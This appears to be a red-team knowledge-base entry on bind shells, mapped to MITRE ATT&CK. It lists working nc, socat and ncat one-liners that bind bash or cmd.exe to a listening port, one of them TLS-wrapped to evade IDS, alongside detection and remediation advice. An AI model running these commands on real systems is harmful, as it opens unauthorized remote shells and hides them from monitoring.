---
id: EXE-BIND-SHELL
title: "Bind Shells (nc / socat / ncat)"
category: execution
attack: ["T1059", "T1059.004", "T1059.003", "T1095"]
platforms: ["linux", "windows"]
tags: ["bind-shell", "netcat", "socat", "ncat"]
tools: ["nc", "socat", "ncat"]
risk: high
---
# Bind Shells (nc / socat / ncat)

> **ATT&CK:** T1059, T1059.004, T1059.003, T1095 · **Category:** Execution · **Platforms:** linux, windows · **OPSEC risk:** high

## Overview

A bind shell has the target open a listening port and bind a command interpreter to it; the attacker then connects inbound. It is used when outbound egress is blocked but the attacker can still reach the target (internal pivots, adjacent network segments, or a box with a routable address). It is noisier and more fragile than a reverse shell because it depends on an inbound path through firewalls/NAT and leaves an obvious listening socket.

## Commands

```bash
# Target-side bind shell on nc builds that support -e (e.g. ncat/OpenBSD-gnu variants).
nc -lvnp <LPORT> -e /bin/bash
# mkfifo bind shell for nc without -e.
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -lvnp <LPORT> > /tmp/f
# Socat bind shell that serves a full TTY and forks per connection.
socat TCP-LISTEN:<LPORT>,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
# Windows bind shell using ncat (ships with Nmap) binding cmd.exe.
ncat -lvnp <LPORT> -e cmd.exe
# TLS-wrapped bind shell to defeat plaintext IDS inspection during authorized testing.
socat OPENSSL-LISTEN:<LPORT>,cert=<CERT>.pem,verify=0,fork EXEC:/bin/bash
# Attacker connects inbound to the target's listener to interact with the shell.
nc <TARGET> <LPORT>
```

## Detection & OPSEC

Very high-signal. A new listening socket is directly observable via `netstat -tnlp`/`ss -lntp` on Linux and `netstat -ano` on Windows, and EDR/host telemetry flags a non-service process (bash, cmd.exe, socat) in LISTEN state. Inbound connection attempts generate firewall accept/deny logs and Sysmon EID 3 on accept. Because the port is attacker-chosen and not a known service, port-scan and listening-port baselines catch it quickly. Plaintext bind shells also expose command output to inline IDS/IPS.

## Remediation

Default-deny inbound host firewalls (Windows Defender Firewall, nftables/iptables) and network ACLs that only permit known service ports neutralise bind shells. Continuously baseline listening ports and alert on unexpected LISTEN sockets owned by shells/interpreters. Enforce application allowlisting to block nc/socat/ncat where not required, and segment networks so an attacker cannot reach arbitrary inbound ports on internal hosts. Monitor for processes such as bash/cmd.exe spawned as children of a listener.

## References

- https://attack.mitre.org/techniques/T1059/
- https://book.hacktricks.xyz/generic-methodologies-and-resources/reverse-shells
- https://lolbas-project.github.io/

